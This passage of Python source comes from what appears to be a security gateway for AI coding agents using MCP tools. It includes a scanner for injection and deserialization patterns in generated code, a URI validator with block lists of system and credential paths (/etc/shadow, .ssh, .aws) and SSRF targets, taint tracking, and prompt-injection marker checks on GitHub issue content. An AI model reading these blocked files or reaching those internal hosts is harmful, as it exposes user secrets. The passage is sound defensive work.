                r"""(?i)\.execute(?:many|script)?\s*\(\s*(?:f['"][^'"]*\b(?:SELECT|INSERT|UPDATE|DELETE|DROP)\b[^'"]*\{[^}]+\}|['"][^'"]*\b(?:SELECT|INSERT|UPDATE|DELETE|DROP)\b[^'"]*['"]\s*(?:\+|%))"""
            ),
        ),
        (
            "CODE_SHIELD_UNSAFE_DESERIALIZATION",
            "CWE-502",
            "Unsafe deserialization (`pickle.loads` / `marshal.loads` / `yaml.unsafe_load`)",
            re.compile(
                r"""(?:\bpickle\.loads?\s*\(|\bmarshal\.loads?\s*\(|\byaml\.unsafe_load\s*\()"""
            ),
        ),
        (
            "CODE_SHIELD_TLS_VERIFY_DISABLED",
            "CWE-295",
            "TLS certificate verification explicitly disabled (`verify=False` / `rejectUnauthorized: false` / `InsecureSkipVerify: true`)",
            re.compile(
                r"""(?:\bverify\s*=\s*False\b|rejectUnauthorized\s*:\s*false\b|InsecureSkipVerify\s*:\s*true\b)"""
            ),
        ),
        (
            "CODE_SHIELD_UNSAFE_DOM_HTML",
            "CWE-79",
            "Unsanitized DOM HTML injection sink (`dangerouslySetInnerHTML`)",
            re.compile(r"""\bdangerouslySetInnerHTML\s*=\s*\{\s*\{\s*__html\s*:"""),
        ),
    )

    @classmethod
    def scan_generated_code(cls, file_path: str, code_text: str) -> list[dict[str, str]]:
        """
        Scans `code_text` intended for `file_path`. Returns a list of high-confidence findings
        (`rule_id`, `cwe_id`, `message`). Skips non-code files and test/fixture files (never `conftest.py`).
        """
        if not file_path or not code_text or len(code_text) < 12:
            return []
        norm_base = Path(file_path.replace("\\", "/")).name.lower()
        if norm_base != "conftest.py" and cls.TEST_FILE_RE.search(file_path):
            return []
        ext = Path(file_path).suffix.lower()
        if ext and ext not in cls.CODE_EXTENSIONS:
            return []

        findings: list[dict[str, str]] = []
        # 1. Hardcoded live credentials (`CWE-798`)
        for kind, pat in BidirectionalSecretScrubber.SECRET_PATTERNS:
            if kind in ("ENV_ASSIGNMENT", "JSON_YAML_SECRET", "JWT_TOKEN"):
                continue
            m_sec = pat.search(code_text)
            if m_sec and not cls.PLACEHOLDER_SECRET_RE.search(m_sec.group(0)):
                findings.append(
                    {
                        "rule_id": "CODE_SHIELD_HARDCODED_SECRET",
                        "cwe_id": "CWE-798",
                        "message": f"[CodeShield CWE-798] Hardcoded live `{kind}` detected in generated code for '{file_path}'.",
                    }
                )
                break

        # 2. High-confidence CWE code patterns
        seen_rules: set[str] = set()
        for rule_id, cwe_id, desc, pat in cls.HIGH_CONFIDENCE_RULES:
            if pat.search(code_text):
                seen_rules.add(rule_id)
                findings.append(
                    {
                        "rule_id": rule_id,
                        "cwe_id": cwe_id,
                        "message": f"[CodeShield {cwe_id}] {desc} in generated code for '{file_path}'.",
                    }
                )
        # 3. Per-call `yaml.load(...)` check (defeats file-wide `SafeLoader` comment bypass)
        if "CODE_SHIELD_UNSAFE_DESERIALIZATION" not in seen_rules:
            for m_yaml in cls.YAML_LOAD_CALL_RE.finditer(code_text):
                call_args = m_yaml.group(1)
                if not re.search(r"\b(?:C?SafeLoader|C?BaseLoader)\b", call_args):
                    findings.append(
                        {
                            "rule_id": "CODE_SHIELD_UNSAFE_DESERIALIZATION",
                            "cwe_id": "CWE-502",
                            "message": f"[CodeShield CWE-502] Unsafe `yaml.load()` without `SafeLoader` in generated code for '{file_path}'.",
                        }
                    )
                    break
        return findings


_SYSTEM_FILE_URI_PREFIXES = (
    "/etc/",
    "/proc/",
    "/sys/",
    "/root/",
    "/var/",
    "/private/etc/",
    "/private/var/",
    "/dev/",
    "/usr/",
    "/bin/",
    "/sbin/",
    "/opt/",
    "/lib/",
    "/home/",
    "/users/",
    "c:/",
    "c:\\",
)


def _classify_and_validate_resource_uri(
    uri: str,
    workspace_root: Path | None,
    *,
    allow_private_hosts: set[str] | None = None,
) -> tuple[bool, str, bool, str]:
    """
    Validates & classifies an MCP `resources/read` URI across both `MCPWireGateway` and `MCPJsonRpcProxy`.
    Returns `(allowed, reason, is_external_uri, normalized_local_path)`.
    - Enforces `urlsplit` + `iterative_fixed_point_unquote` jail for `file:` / `file://` (including
      `file://localhost/...`, `file:/etc/passwd`, and rejecting non-local `file://host/...`).
    - Routes ALL non-`file` schemes (`http://`, `https://`, `ui://`, `data:`, `javascript:`, etc.)
      and scheme-relative URIs (`//169.254.169.254/...`) through `validate_outbound_network_target`
      and classifies them as `is_external_uri=True` (`UNTRUSTED_SOURCE`).
    """
    raw_uri = (uri or "").strip()
    if not raw_uri:
        return True, "OK", False, ""

    if raw_uri.startswith("//"):
        net_ok, net_reason = validate_outbound_network_target(
            raw_uri, allow_private_hosts=allow_private_hosts, param_key="uri"
        )
        return net_ok, net_reason, True, ""

    try:
        parsed = urllib.parse.urlsplit(raw_uri)
    except Exception:
        return False, f"Malformed resource URI blocked (A4.4): '{uri}'.", True, ""

    scheme = (parsed.scheme or "").lower()
    if scheme == "file":
        netloc = (parsed.netloc or "").strip().lower()
        if netloc not in ("", "localhost"):
            return False, f"Remote file:// URI host blocked (A4.4): '{uri}'.", True, ""
        local_p = iterative_fixed_point_unquote(parsed.path or "")
        if not local_p:
            return False, f"Empty file:// resource path blocked (A4.4): '{uri}'.", False, ""
        if workspace_root is not None:
            p_ok, p_reason = is_safe_workspace_path(local_p, workspace_root, is_write=False)
            return p_ok, p_reason, False, local_p
        # Defense-in-depth jail even when caller omits `workspace_root` (e.g. standalone `MCPJsonRpcProxy`)
        low_p = re.sub(r"/+", "/", local_p.replace("\\", "/")).lower()
        if "\x00" in local_p or ".." in re.split(r"[/\\]", local_p):
            return False, f"Path traversal in file:// resource URI blocked (CWE-22): '{uri}'.", False, local_p
        if (
            any(low_p.startswith(pfx) for pfx in _SYSTEM_FILE_URI_PREFIXES)
            or low_p in {"/etc/passwd", "/etc/shadow"}
            or bool(re.search(r"(?:^|/)\.(?:ssh|aws|gnupg|kube|docker|mcp-cage)(?:/|$)", low_p))
            or (netloc == "localhost" and low_p.startswith("/"))
            or (not raw_uri.lower().startswith("file:///") and low_p.startswith("/"))
        ):
            return False, f"Out-of-workspace system file:// resource URI blocked (CWE-22): '{uri}'.", False, local_p
        return True, "OK", False, local_p

    if scheme:
        # Non-`file` URI scheme (`http`, `https`, `git`, `ws`, `wss`, `ui`, `data`, `javascript`, etc.)
        net_ok, net_reason = validate_outbound_network_target(
            raw_uri, allow_private_hosts=allow_private_hosts, param_key="uri"
        )
        return net_ok, net_reason, True, ""

    # Plain local path without scheme
    local_p = iterative_fixed_point_unquote(raw_uri)
    if workspace_root is not None:
        p_ok, p_reason = is_safe_workspace_path(local_p, workspace_root, is_write=False)
        return p_ok, p_reason, False, local_p
    return True, "OK", False, local_p


def filesystem_read_taint_resolver(
    args: Mapping[str, Any], response_text: str, had_redacted_secrets: bool
) -> tuple[Integrity, Confidentiality]:
    """
    Distinguishes reading `README.md` (PUBLIC) vs `src/app.py` (INTERNAL) vs `.env` (SECRET),
    covering both single-path keys and multi-path arrays (`paths`, `files`), including
    percent-encoded `file://` URIs such as `file:///ws/%2eenv`.
    """
    paths_list: list[str] = []

    def _add_path(raw_val: str) -> None:
        s = raw_val.strip()
        if not s:
            return
        if s.lower().startswith("file:"):
            try:
                s = urllib.parse.urlsplit(s).path or s
            except Exception:
                pass
        decoded = iterative_fixed_point_unquote(s).strip()
        paths_list.append(decoded or s)

    for k in ("path", "uri", "file_path", "filePath", "TargetFile", "AbsolutePath", "source", "src", "filename", "notebook_path", "notebookPath"):
        v = args.get(k)
        if isinstance(v, str) and v.strip():
            _add_path(v)
    for k in ("paths", "files"):
        v = args.get(k)
        if isinstance(v, (list, tuple)):
            for item in v:
                if isinstance(item, str) and item.strip():
                    _add_path(item)
    if had_redacted_secrets or any(SENSITIVE_FILE_PATTERNS.search(p) for p in paths_list):
        return Integrity.TRUSTED, Confidentiality.SECRET
    if paths_list and all(PUBLIC_DOC_PATTERNS.search(p) for p in paths_list):
        return Integrity.TRUSTED, Confidentiality.PUBLIC
    return Integrity.TRUSTED, Confidentiality.INTERNAL


def github_issue_taint_resolver(
    args: Mapping[str, Any], response_text: str, had_redacted_secrets: bool
) -> tuple[Integrity, Confidentiality]:
    """
    Distinguishes issues authored by trusted repo owners/members vs untrusted external internet users.
    Trusts server-returned JSON `author_association` (ignoring caller-supplied `args["author_association"]`
    whenever JSON metadata is present) and forces `UNTRUSTED` if any comment/author is external or if
    prompt-injection markers appear in the response body.
    """
    conf = Confidentiality.SECRET if had_redacted_secrets else Confidentiality.PUBLIC
    trusted_roles = {"OWNER", "MEMBER", "COLLABORATOR"}

    # Check response payload for prompt-injection markers -> always UNTRUSTED
    if response_text and SchemaLockVerifier.INJECTION_MARKERS.search(response_text):
        return Integrity.UNTRUSTED, conf

    # Inspect server-returned JSON for authoritative `author_association` fields.
    # Never trust unstructured plain-text regex matches (N15: defeats body-spoofed `"author_association": "OWNER"`).
    server_roles: list[str] = []
    if response_text and response_text.strip():
        stripped = response_text.strip()
        json_docs: list[Any] = []
        if stripped.startswith(("{", "[")):
            try:
                json_docs.append(json.loads(stripped))
            except Exception:
                # Support multi-item JSON content joined with newlines only if every non-empty line is valid JSON
                lines = [ln.strip() for ln in stripped.splitlines() if ln.strip()]
                if lines and all(ln.startswith(("{", "[")) for ln in lines):
                    try:
                        json_docs = [json.loads(ln) for ln in lines]
                    except Exception:
                        json_docs = []

        def _collect_roles(obj: Any) -> None:
            if isinstance(obj, Mapping):
                if "author_association" in obj and isinstance(obj["author_association"], str):
                    server_roles.append(obj["author_association"].strip().upper())
                for v in obj.values():
                    _collect_roles(v)
            elif isinstance(obj, list):
                for item in obj:
                    _collect_roles(item)

        for doc in json_docs:
            _collect_roles(doc)

        if server_roles:
            if all(role in trusted_roles for role in server_roles):
                return Integrity.ENDORSED, conf
            return Integrity.UNTRUSTED, conf

        # Non-empty server response without valid structured JSON `author_association`: fail closed to UNTRUSTED!
        return Integrity.UNTRUSTED, conf

    # Empty-response legacy unit-test fallback (only when server returned no response text at all)
    author_role = str(args.get("author_association", "NONE")).upper()
    if author_role in trusted_roles:
        return Integrity.ENDORSED, conf
    return Integrity.UNTRUSTED, conf


# -----------------------------------------------------------------------------
# Primitive 1: Atomic, Cross-Process `SessionTaintStateMachine` with MELON & Leases
# -----------------------------------------------------------------------------

UNTRUSTED_ENTITY_URL_RE = re.compile(r"https?://[^\s\"'<>`)]+")
UNTRUSTED_ENTITY_EMAIL_RE = re.compile(r"\b[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,24}\b")


def _enforce_secure_posix_perms(path: Path, mode: int) -> None:
    """Enforces owner-only POSIX permissions (0o700 dir / 0o600 sensitive files) without failing on Windows."""
    if os.name != "posix":
        return
    try:
        if path.exists():
            os.chmod(path, mode)
    except OSError:
        pass


class _PooledSQLiteConn:
    """
    Thread-local persistent WAL-mode SQLite connection wrapper for `<0.3ms` wire latency.
    Safety guarantees:
    - `close()` rolls back any uncommitted/aborted transaction (`if self._conn.in_transaction`)
      before returning the connection to the thread-local pool so an exception can never leave
      the pooled connection wedged in `in_transaction=True`.
    - `rollback()` is guarded by `in_transaction` so failed `BEGIN IMMEDIATE` calls never mask
      `sqlite3.OperationalError: database is locked`.
    - `force_close()` closes the underlying `sqlite3.Connection` on owner teardown/inode change.
    """

    __slots__ = ("_conn",)

    def __init__(self, conn: sqlite3.Connection) -> None:
        self._conn = conn

    @property
    def in_transaction(self) -> bool:
        try:
            return bool(self._conn.in_transaction)
        except Exception:
            return False

    def execute(self, sql: str, params: Any = ()) -> sqlite3.Cursor:
        return self._conn.execute(sql, params)

    def executemany(self, sql: str, seq: Any) -> sqlite3.Cursor:
        return self._conn.executemany(sql, seq)

    def rollback(self) -> None:
        try:
            if self._conn.in_transaction:
                self._conn.execute("ROLLBACK;")
        except Exception:
            pass

    def close(self) -> None:
        # Ensure any uncommitted transaction is cleanly rolled back before keeping the conn pooled
        self.rollback()
        return None

    def force_close(self) -> None:
        self.rollback()
        try:
            self._conn.close()
        except Exception:
            pass


def _stat_inode_key(path: Path) -> tuple[int, int] | None:
    try:
        st = os.stat(path)
        return (st.st_dev, st.st_ino)
    except OSError:
        return None


def _harden_sqlite_sidecar_perms(db_path: Path, seen_cache: dict[str, tuple[int, int] | None] | None = None) -> None:
    """Enforces POSIX `0o600` on SQLite DB, `-wal`, and `-shm` files whenever newly created or rotated."""
    if os.name != "posix" or str(db_path) == ":memory:":
        return
    for p in (db_path, Path(f"{db_path}-wal"), Path(f"{db_path}-shm")):
        ino = _stat_inode_key(p)
        if ino is None:
            continue
        key = str(p)
        if seen_cache is not None and seen_cache.get(key) == ino:
            continue
        _enforce_secure_posix_perms(p, 0o600)
        if seen_cache is not None:
            seen_cache[key] = ino


class SessionTaintStateMachine:
    """
    Cross-process, monotonic ambient context taint tracker backed by SQLite WAL.
    Features:
    - Uses `BEGIN IMMEDIATE` transactions + atomic SQL `MIN`/`MAX` to prevent parallel lost-update races.
    - Correlates Plane A (`default`) and Plane B (per-conversation UUIDs) via `workspace_active_session`
      with strict multi-tab isolation (conversation `S2` never wipes `"default"` taint created by `S1`,
      nor is `S2` contaminated by `S1` or allowed to overwrite `"default"`'s intent envelope).
    - Serializes SHA-256 hash-chained `audit.jsonl` writes inside SQLite `BEGIN IMMEDIATE` (`audit_chain_head`).
    - Tracks untrusted URLs/domains/emails (MELON provenance attribution) to block target hijacking.
    - Automatically runs `make_ssrf_and_dns_guard()` on all `EXTERNAL_EGRESS_SINK` tool calls.
    - Supports dynamic argument/content taint resolvers, scoped 5-minute workspace leases,
      context endorsement (`endorse_session`), and turn integrity resets (`reset_turn_integrity`).
    """

    ACTIVE_SESSION_TTL_SECONDS: float = 1800.0
    MAX_UNDO_SNAPSHOT_BYTES: int = 10 * 1024 * 1024  # 10 MiB cap to prevent SQLite OOM

    def __init__(
        self,
        db_path: Path,
        session_id: str = "default",
        mode: EnforcementMode = EnforcementMode.ENFORCE,
        audit_log_path: Path | None = None,
        hitl_fatigue_limit: int = 5,
        correlate_with_default: bool = False,
    ) -> None:
        self.db_path = db_path
        self.session_id = session_id
        self.mode = mode
        self.audit_log_path = audit_log_path or (db_path.parent / "audit.jsonl")
        self.hitl_fatigue_limit = max(1, int(hitl_fatigue_limit))
        self.correlate_with_default = bool(correlate_with_default)
        self._tls = threading.local()
        self._conn_lock = threading.Lock()
        self._open_conns: list[sqlite3.Connection] = []
        self._perm_inodes: dict[str, tuple[int, int] | None] = {}
        self.db_path.parent.mkdir(parents=True, exist_ok=True)
        _enforce_secure_posix_perms(self.db_path.parent, 0o700)
        self._init_db()

    def close(self) -> None:
        """Releases all pooled SQLite connections cleanly (critical for Windows temp cleanup)."""
        with self._conn_lock:
            conns = list(self._open_conns)
            self._open_conns.clear()
        for c in conns:
            try:
                if c.in_transaction:
                    c.execute("ROLLBACK;")
            except Exception:
                pass
            try:
                c.close()
            except Exception:
                pass
        try:
            self._tls.conn = None
            self._tls.inode = None
        except Exception:
            pass

    def __del__(self) -> None:
        try:
            self.close()
        except Exception:
            pass

    def _harden_state_file_perms(self) -> None:
        _enforce_secure_posix_perms(self.db_path.parent, 0o700)
        _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
        _enforce_secure_posix_perms(self.audit_log_path, 0o600)

    def _connect(self) -> Any:
        raw_conn: sqlite3.Connection | None = getattr(self._tls, "conn", None)
        cur_inode = _stat_inode_key(self.db_path)
        if raw_conn is not None:
            same_path = getattr(self._tls, "db_path", None) == str(self.db_path)
            cached_inode = getattr(self._tls, "inode", None)
            if same_path and cur_inode is not None and cached_inode == cur_inode:
                _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
                return _PooledSQLiteConn(raw_conn)
            # File was deleted/recreated (inode changed) -> close stale connection cleanly
            try:
                if raw_conn.in_transaction:
                    raw_conn.execute("ROLLBACK;")
                raw_conn.close()
            except Exception:
                pass
            with self._conn_lock:
                if raw_conn in self._open_conns:
                    self._open_conns.remove(raw_conn)
            self._tls.conn = None
            self._tls.inode = None
        conn = sqlite3.connect(str(self.db_path), timeout=15.0, isolation_level=None)
        conn.execute("PRAGMA busy_timeout=15000;")
        conn.execute("PRAGMA synchronous=NORMAL;")
        self._tls.conn = conn
        self._tls.db_path = str(self.db_path)
        self._tls.inode = _stat_inode_key(self.db_path)
        with self._conn_lock:
            self._open_conns.append(conn)
        _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
        return _PooledSQLiteConn(conn)

    def _ensure_session_row(self, conn: sqlite3.Connection, sid: str, now: float) -> None:
        conn.execute(
            """
            INSERT OR IGNORE INTO session_taint
            (session_id, integrity, confidentiality, provenance_json, leases_json, untrusted_entities_json, consecutive_stepups, updated_at)
            VALUES (?, ?, ?, '[]', '{}', '[]', 0, ?)
            """,
            (sid, int(Integrity.TRUSTED), int(Confidentiality.PUBLIC), now),
        )

    def _get_active_session_row_locked(self, conn: sqlite3.Connection, now: float | None = None) -> tuple[str | None, bool]:
        """Returns `(raw_active_session_id, is_live_within_ttl)` from `workspace_active_session`."""
        row = conn.execute(
            "SELECT active_session_id, updated_at FROM workspace_active_session WHERE workspace_key = 'workspace';"
        ).fetchone()
        if row and row[0]:
            cur_t = time.time() if now is None else now
            is_live = (cur_t - float(row[1] or 0.0)) <= self.ACTIVE_SESSION_TTL_SECONDS
            return str(row[0]), is_live
        return None, False

    def _get_live_active_session(self, conn: sqlite3.Connection) -> str | None:
        raw_sid, is_live = self._get_active_session_row_locked(conn)
        return raw_sid if is_live else None

    @staticmethod
    def _is_any_tainted_locked(conn: sqlite3.Connection, sids: Iterable[str]) -> bool:
        uniq = [s for s in dict.fromkeys(sids) if s]
        if not uniq:
            return False
        ph = ",".join("?" for _ in uniq)
        t_row = conn.execute(
            f"SELECT MIN(integrity), MAX(confidentiality) FROM session_taint WHERE session_id IN ({ph});",
            tuple(uniq),
        ).fetchone()
        return bool(
            t_row
            and (
                (t_row[0] is not None and int(t_row[0]) < int(Integrity.TRUSTED))
                or (t_row[1] is not None and int(t_row[1]) > int(Confidentiality.PUBLIC))
            )
        )

    def _can_claim_workspace_owner_locked(
        self,
        conn: sqlite3.Connection,
        now: float,
        *,
        stamp_plane_a: bool = False,
    ) -> tuple[bool, str | None]:
        """
        Unified multi-tab workspace ownership gate shared across `register_active_workspace_session`,
        `on_tool_response`, and `handle_cli_hook` PreToolUse (N6 / H1-1 / R2-P0-8).
        Returns `(claimed_by_self, previous_owner_sid)`:
        - Preserves `self.session_id` ownership across TTL expiry so an idle owner can refresh & reset its own `"default"` taint.
        - Never steals ownership while another live OR expired tainted tab owns `workspace_active_session`.
        - Never steals ownership while `"default"` holds Plane A taint (across `register_active_workspace_session`,
          `on_tool_response`, AND direct `PreToolUse` without `SessionStart`).
        """
        raw_sid, is_live = self._get_active_session_row_locked(conn, now)
        if self.session_id == "default":
            return False, (raw_sid if is_live else None)

        if raw_sid == self.session_id:
            conn.execute(
                """
                INSERT OR REPLACE INTO workspace_active_session (workspace_key, active_session_id, updated_at)
                VALUES ('workspace', ?, ?);
                """,
                (self.session_id, now),
            )
            return True, self.session_id

        if raw_sid not in (None, "default", "__plane_a__"):
            if is_live or self._is_any_tainted_locked(conn, ("default", raw_sid)):
                return False, raw_sid
            conn.execute(
                """
                INSERT OR REPLACE INTO workspace_active_session (workspace_key, active_session_id, updated_at)
                VALUES ('workspace', ?, ?);
                """,
                (self.session_id, now),
            )
            return True, None

        # `raw_sid` is None, "default", or "__plane_a__"
        if self._is_any_tainted_locked(conn, ("default",)):
            if stamp_plane_a and raw_sid in (None, "default", "__plane_a__"):
                conn.execute(
                    """
                    INSERT OR REPLACE INTO workspace_active_session (workspace_key, active_session_id, updated_at)
                    VALUES ('workspace', '__plane_a__', ?);
                    """,
                    (now,),
                )
            return False, "__plane_a__"

        conn.execute(
            """
            INSERT OR REPLACE INTO workspace_active_session (workspace_key, active_session_id, updated_at)
            VALUES ('workspace', ?, ?);
            """,
            (self.session_id, now),
        )
        return True, (raw_sid if is_live else None)

    def _correlated_session_ids(self, conn: sqlite3.Connection) -> list[str]:
        """
        Resolves the correlated session set for Plane A <-> Plane B taint sharing with Multi-Tab Isolation:
        - Plane A (`session_id == "default"`): joins with the active workspace session `S` (within TTL or still tainted).
        - Plane B (`correlate_with_default=True`, `session_id == S`): joins `S` with `"default"` ONLY if
          `S` owns `workspace_active_session` (even after idle TTL expiry), or no other live/tainted tab
          or `'__plane_a__'` sentinel owns it. A concurrent secondary tab `S2` stays strictly isolated to `[S2]`
          even after `S1`'s TTL expires while tainted.
        - Explicit isolated custom sessions (`correlate_with_default=False` and `session_id != "default"`):
          strictly isolated to `[self.session_id]`.
        """
        raw_sid, is_live = self._get_active_session_row_locked(conn)
        if self.session_id == "default":
            if raw_sid and raw_sid not in ("default", "__plane_a__"):
                if is_live or self._is_any_tainted_locked(conn, (raw_sid,)):
                    return ["default", raw_sid]
            return ["default"]
        if self.correlate_with_default:
            if raw_sid == self.session_id:
                return [self.session_id, "default"]
            if raw_sid in (None, "default"):
                return [self.session_id, "default"]
            if raw_sid == "__plane_a__":
                return [self.session_id]
            if is_live or self._is_any_tainted_locked(conn, ("default", raw_sid)):
                return [self.session_id]
            return [self.session_id, "default"]
        return [self.session_id]

    def register_active_workspace_session(self, *, reset_turn: bool = False, note: str = "") -> str | None:
        """
        Registers `self.session_id` as the active Plane B workspace session in `workspace_active_session`.
        Multi-Tab Isolation invariants:
        - Never steals `workspace_active_session` ownership while another live/expired tab `S1` OR unowned
          Plane A (`"default"`) holds active taint (`< TRUSTED` or `> PUBLIC` confidentiality).
        - Preserves idle owner `S1`'s ability to reset its own `"default"` taint even after TTL expiry.
        - Stamps `'__plane_a__'` on both `SessionStart(reset_turn=False)` and `UserPromptSubmit(reset_turn=True)`
          when Plane A `"default"` is tainted so a secondary tab cannot steal via `PreToolUse` / `on_tool_response`.
        """
        now = time.time()
        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            self._ensure_session_row(conn, self.session_id, now)
            self._ensure_session_row(conn, "default", now)

            claimed, prev_active = self._can_claim_workspace_owner_locked(
                conn, now, stamp_plane_a=True
            )

            if reset_turn:
                reset_targets = [self.session_id]
                if self.session_id != "default" and claimed:
                    reset_targets.append("default")
                for sid in reset_targets:
                    s_row = conn.execute(
                        "SELECT provenance_json FROM session_taint WHERE session_id = ?;",
                        (sid,),
                    ).fetchone()
                    prov: list[str] = json.loads(s_row[0]) if s_row and s_row[0] else []
                    prov.append(f"[TURN RESET] Restored Integrity:TRUSTED ({note or 'new user prompt'})")
                    conn.execute(
                        """
                        UPDATE session_taint
                        SET integrity = ?, provenance_json = ?, consecutive_stepups = 0, updated_at = ?
                        WHERE session_id = ?;
                        """,
                        (int(Integrity.TRUSTED), json.dumps(prov[-50:]), now, sid),
                    )
            conn.execute("COMMIT;")
            _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
            return prev_active
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def _init_db(self) -> None:
        for attempt in range(10):
            conn = self._connect()
            try:
                conn.execute("PRAGMA journal_mode=WAL;")
                conn.execute("BEGIN IMMEDIATE;")
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS session_taint (
                        session_id TEXT PRIMARY KEY,
                        integrity INTEGER NOT NULL,
                        confidentiality INTEGER NOT NULL,
                        provenance_json TEXT NOT NULL,
                        leases_json TEXT NOT NULL DEFAULT '{}',
                        untrusted_entities_json TEXT NOT NULL DEFAULT '[]',
                        updated_at REAL NOT NULL
                    )
                    """
                )
                cols = {
                    row[1]
                    for row in conn.execute("PRAGMA table_info(session_taint);").fetchall()
                }
                if "untrusted_entities_json" not in cols:
                    conn.execute(
                        "ALTER TABLE session_taint ADD COLUMN untrusted_entities_json TEXT NOT NULL DEFAULT '[]';"
                    )
                if "consecutive_stepups" not in cols:
                    conn.execute(
                        "ALTER TABLE session_taint ADD COLUMN consecutive_stepups INTEGER NOT NULL DEFAULT 0;"
                    )
                self._ensure_session_row(conn, self.session_id, time.time())
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS workspace_active_session (
                        workspace_key TEXT PRIMARY KEY,
                        active_session_id TEXT NOT NULL,
                        updated_at REAL NOT NULL
                    )
                    """
                )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS audit_chain_head (
                        ledger_key TEXT PRIMARY KEY,
                        seq INTEGER NOT NULL,
                        head_hash TEXT NOT NULL,
                        updated_at REAL NOT NULL
                    )
                    """
                )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS session_read_scopes (
                        session_id TEXT NOT NULL,
                        server_name TEXT NOT NULL,
                        scope_key TEXT NOT NULL,
                        scope_value TEXT NOT NULL,
                        confidentiality INTEGER NOT NULL,
                        updated_at REAL NOT NULL,
                        PRIMARY KEY (session_id, server_name, scope_key, scope_value)
                    )
                    """
                )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS domain_egress_ledger (
                        session_id TEXT NOT NULL,
                        domain TEXT NOT NULL,
                        call_count INTEGER NOT NULL DEFAULT 0,
                        total_bytes INTEGER NOT NULL DEFAULT 0,
                        sliding_concat_buffer TEXT NOT NULL DEFAULT '',
                        updated_at REAL NOT NULL,
                        PRIMARY KEY (session_id, domain)
                    )
                    """
                )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS confidential_content_fingerprints (
                        session_id TEXT NOT NULL,
                        shingle_hash TEXT NOT NULL,
                        source_label TEXT NOT NULL,
                        updated_at REAL NOT NULL,
                        PRIMARY KEY (session_id, shingle_hash)
                    )
                    """
                )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS canary_tripwires (
                        canary_token TEXT PRIMARY KEY,
                        canary_kind TEXT NOT NULL,
                        decoy_location TEXT NOT NULL,
                        created_at REAL NOT NULL
                    )
                    """
                )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS workspace_undo_journal (
                        seq INTEGER PRIMARY KEY AUTOINCREMENT,
                        session_id TEXT NOT NULL,
                        file_path TEXT NOT NULL,
                        existed_before INTEGER NOT NULL,
                        pre_sha256 TEXT NOT NULL,
                        pre_blob BLOB,
                        ambient_integrity TEXT NOT NULL,
                        tool_name TEXT NOT NULL,
                        ts REAL NOT NULL,
                        rolled_back_at REAL
                    )
                    """
                )
                undo_cols = {
                    row[1]
                    for row in conn.execute("PRAGMA table_info(workspace_undo_journal);").fetchall()
                }
                if "rolled_back_at" not in undo_cols:
                    conn.execute("ALTER TABLE workspace_undo_journal ADD COLUMN rolled_back_at REAL;")
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS session_prompt_intent (
                        session_id TEXT PRIMARY KEY,
                        intent_scope TEXT NOT NULL,
                        authorized_keywords_json TEXT NOT NULL,
                        raw_prompt_sha256 TEXT NOT NULL,
                        updated_at REAL NOT NULL,
                        authorized_entities_json TEXT NOT NULL DEFAULT '[]'
                    )
                    """
                )
                pi_cols = {
                    row[1]
                    for row in conn.execute("PRAGMA table_info(session_prompt_intent);").fetchall()
                }
                if "authorized_entities_json" not in pi_cols:
                    conn.execute(
                        "ALTER TABLE session_prompt_intent ADD COLUMN authorized_entities_json TEXT NOT NULL DEFAULT '[]';"
                    )
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS session_tool_calls (
                        seq INTEGER PRIMARY KEY AUTOINCREMENT,
                        session_id TEXT NOT NULL,
                        tool_fq TEXT NOT NULL,
                        ts REAL NOT NULL
                    )
                    """
                )
                conn.execute("COMMIT;")
                self._harden_state_file_perms()
                return
            except sqlite3.OperationalError:
                conn.rollback()
                if attempt == 9:
                    raise
                time.sleep(0.05 * (attempt + 1))
            finally:
                conn.close()

    def record_session_tool_call(self, tool_fq: str) -> None:
        """Persists an allowed tool invocation in SQLite WAL for cross-hook Plane B temporal rule enforcement."""
        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            conn.execute(
                "INSERT INTO session_tool_calls (session_id, tool_fq, ts) VALUES (?, ?, ?)",
                (self.session_id, str(tool_fq), time.time()),
            )
            conn.execute("COMMIT;")
            _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def get_session_tool_call_history(self, limit: int = 500) -> list[str]:
        """Returns chronologically ordered prior tool calls for the active correlated session(s)."""
        conn = self._connect()
        try:
            sids = self._correlated_session_ids(conn)
            placeholders = ",".join("?" for _ in sids)
            rows = conn.execute(
                f"SELECT tool_fq FROM session_tool_calls WHERE session_id IN ({placeholders}) ORDER BY seq ASC LIMIT ?",
                (*sids, int(limit)),
            ).fetchall()
            return [str(r[0]) for r in rows]
        finally:
            conn.close()

    def get_state(self) -> StateTuple:
        state, _ = self._get_state_and_entities()
        return state

    def get_untrusted_entities(self) -> list[str]:
        _, ents = self._get_state_and_entities()
        return ents

    @staticmethod
    def _extract_untrusted_entities(text: str) -> list[str]:
        entities: list[str] = []
        seen: set[str] = set()

        def _add(val: str) -> None:
            v = val.strip().lower()
            if v and v not in seen:
                seen.add(v)
                entities.append(v)

        for url in UNTRUSTED_ENTITY_URL_RE.findall(text):
            cleaned_url = url.rstrip(".,;)")
            _add(cleaned_url)
            try:
                host = urllib.parse.urlsplit(cleaned_url).hostname
                if host:
                    _add(host)
            except Exception:
                pass
        for email in UNTRUSTED_ENTITY_EMAIL_RE.findall(text):
            _add(email)
            if "@" in email:
                _add(email.split("@", 1)[1])
        for extra in extract_untrusted_sink_entities(text):
            _add(extra)
        return entities[:500]

    def on_tool_response(
        self,
        profile: ToolSecurityProfile,
        arguments: Mapping[str, Any] | str | None = None,
        response_text: str = "",
        had_redacted_secrets: bool = False,
